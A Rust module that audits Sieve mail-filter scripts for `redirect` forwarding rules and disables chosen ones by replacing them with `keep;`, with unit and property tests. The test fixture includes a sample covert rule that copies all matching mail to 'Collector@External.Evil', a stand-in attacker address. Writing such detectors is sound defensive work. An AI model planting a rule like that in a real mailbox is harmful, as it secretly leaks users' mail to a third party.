//! Auditing Sieve scripts for automatic forwarding: where `redirect` sends mail, and turning
//! one off without breaking the script.
//!
//! The scanner understands enough of RFC 5228 lexically (comments, quoted strings, `text:`
//! blocks, string lists) never to mistake a `redirect` inside a string or comment for a
//! command. Anything it cannot read stops the scan: the addresses found so far are returned.

/// Longest script scanned (larger scripts are scanned up to here).
const MAX_SCRIPT: usize = 1 << 20;

#[derive(Debug, Clone, PartialEq, Eq)]
enum Token {
    Word(String),
    Str(String),
    Punct(u8),
}

struct Lexer<'a> {
    b: &'a [u8],
    i: usize,
}

impl Lexer<'_> {
    /// The next token with its byte range, `None` at the end or on unreadable input.
    fn next(&mut self) -> Option<(Token, usize, usize)> {
        loop {
            let c = *self.b.get(self.i)?;
            if c.is_ascii_whitespace() {
                self.i += 1;
            } else if c == b'#' {
                while self.b.get(self.i).is_some_and(|&c| c != b'\n') {
                    self.i += 1;
                }
            } else if self.b.get(self.i..).is_some_and(|r| r.starts_with(b"/*")) {
                let end = self.b.get(self.i + 2..)?.windows(2).position(|w| w == b"*/")?;
                self.i += end + 4;
            } else {
                break;
            }
        }
        let start = self.i;
        let c = *self.b.get(self.i)?;
        if c == b'"' {
            let mut out = Vec::new();
            self.i += 1;
            loop {
                match *self.b.get(self.i)? {
                    b'\\' => {
                        out.push(*self.b.get(self.i + 1)?);
                        self.i += 2;
                    }
                    b'"' => {
                        self.i += 1;
                        break;
                    }
                    other => {
                        out.push(other);
                        self.i += 1;
                    }
                }
            }
            return Some((Token::Str(String::from_utf8_lossy(&out).into_owned()), start, self.i));
        }
        if self.b.get(self.i..).is_some_and(|r| r.len() >= 5 && r.get(..5).is_some_and(|p| p.eq_ignore_ascii_case(b"text:"))) {
            // Multi-line string: up to a line holding a single ".".
            let body = self.b.get(self.i..)?;
            let first_nl = body.iter().position(|&c| c == b'\n')? + 1;
            let rest = body.get(first_nl..)?;
            let mut at = 0;
            let mut text = Vec::new();
            loop {
                let line_end = rest.get(at..)?.iter().position(|&c| c == b'\n').map_or(rest.len(), |p| at + p + 1);
                let line = rest.get(at..line_end)?;
                if line.strip_suffix(b"\n").map(|l| l.strip_suffix(b"\r").unwrap_or(l)) == Some(b".") {
                    self.i += first_nl + line_end;
                    break;
                }
                // Dot-stuffing: a leading ".." stands for ".".
                text.extend_from_slice(if line.starts_with(b"..") { line.get(1..).unwrap_or_default() } else { line });
                if line_end >= rest.len() {
                    return None;
                }
                at = line_end;
            }
            return Some((Token::Str(String::from_utf8_lossy(&text).trim().to_owned()), start, self.i));
        }
        if c.is_ascii_alphanumeric() || c == b'_' || c == b':' {
            while self.b.get(self.i).is_some_and(|&c| c.is_ascii_alphanumeric() || c == b'_' || c == b':') {
                self.i += 1;
            }
            let word = String::from_utf8_lossy(self.b.get(start..self.i)?).to_ascii_lowercase();
            return Some((Token::Word(word), start, self.i));
        }
        self.i += 1;
        Some((Token::Punct(c), start, self.i))
    }
}

/// A `redirect` command: its targets and byte range (through the `;`).
struct Redirect {
    targets: Vec<String>,
    start: usize,
    end: usize,
}

fn redirect_commands(script: &str) -> Vec<Redirect> {
    let b = script.as_bytes();
    let mut lx = Lexer { b: b.get(..MAX_SCRIPT.min(b.len())).unwrap_or(b), i: 0 };
    let mut out = Vec::new();
    // A command starts the script or follows `;`, `{` or `}`.
    let mut at_command = true;
    while let Some((tok, start, _)) = lx.next() {
        match tok {
            Token::Word(w) if at_command && w == "redirect" => {
                let mut targets = Vec::new();
                let end = loop {
                    match lx.next() {
                        Some((Token::Str(s), _, _)) => targets.push(s.trim().to_ascii_lowercase()),
                        Some((Token::Punct(b';'), _, e)) => break Some(e),
                        Some(_) => {}
                        None => break None,
                    }
                };
                let Some(end) = end else { break };
                out.push(Redirect { targets, start, end });
                at_command = true;
            }
            Token::Punct(b';' | b'{' | b'}') => at_command = true,
            _ => at_command = false,
        }
    }
    out
}

/// Every address `script` redirects mail to (lowercase, without duplicates, in order).
#[must_use]
pub fn sieve_redirects(script: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for r in redirect_commands(script) {
        for t in r.targets {
            if !t.is_empty() && !out.contains(&t) {
                out.push(t);
            }
        }
    }
    out
}

/// `script` with every `redirect` to `target` replaced by `keep;` (the mail stays delivered)
/// and a comment saying so; `None` when no such command exists.
#[must_use]
pub fn disable_redirect(script: &str, target: &str) -> Option<String> {
    let target = target.trim().to_ascii_lowercase();
    let hits: Vec<Redirect> = redirect_commands(script).into_iter().filter(|r| r.targets.contains(&target)).collect();
    if hits.is_empty() {
        return None;
    }
    let note: String = target.chars().filter(|c| !c.is_control() && *c != '*' && *c != '/').collect();
    let mut out = String::with_capacity(script.len());
    let mut last = 0;
    for r in hits {
        out.push_str(script.get(last..r.start)?);
        out.push_str(&format!("keep; /* VietMail: chuyển tiếp tới {note} đã tắt */"));
        last = r.end;
    }
    out.push_str(script.get(last..)?);
    Some(out)
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used)]

    use super::*;

    const SCRIPT: &str = "require [\"copy\", \"vacation\"];\r\n\
        # redirect \"comment@not.real\";\r\n\
        if header :contains \"subject\" \"redirect\" {\r\n    redirect :copy \"Collector@External.Evil\";\r\n}\r\n\
        vacation text:\r\nredirect \"in-text@not.real\";\r\n.\r\n;\r\n\
        redirect \"boss@company.example\";\r\n";

    /// folders-labels-rules › Phát hiện quy tắc chuyển tiếp trái phép ra tên miền bên ngoài.
    #[test]
    fn redirects_are_found_only_where_they_are_commands() {
        assert_eq!(sieve_redirects(SCRIPT), ["collector@external.evil", "boss@company.example"]);
        assert!(sieve_redirects("keep;").is_empty());
        // Unterminated input stops the scan without panicking.
        assert_eq!(sieve_redirects("redirect \"a@b.c\""), Vec::<String>::new());
        assert_eq!(sieve_redirects("/* never closed redirect \"x@y\";"), Vec::<String>::new());
    }

    #[test]
    fn disabling_keeps_delivery_and_the_rest_of_the_script() {
        let fixed = disable_redirect(SCRIPT, "collector@external.evil").unwrap();
        assert!(fixed.contains("keep; /* VietMail: chuyển tiếp tới collector@external.evil đã tắt */\r\n}"), "{fixed}");
        assert_eq!(sieve_redirects(&fixed), ["boss@company.example"]);
        assert!(fixed.contains("vacation text:") && fixed.contains("# redirect \"comment@not.real\""));
        assert_eq!(disable_redirect(SCRIPT, "nobody@x.example"), None);
    }

    proptest::proptest! {
        #[test]
        fn arbitrary_scripts_never_panic(s in "\\PC{0,200}") {
            let _ = sieve_redirects(&s);
            let _ = disable_redirect(&s, "a@b.c");
        }
    }
}
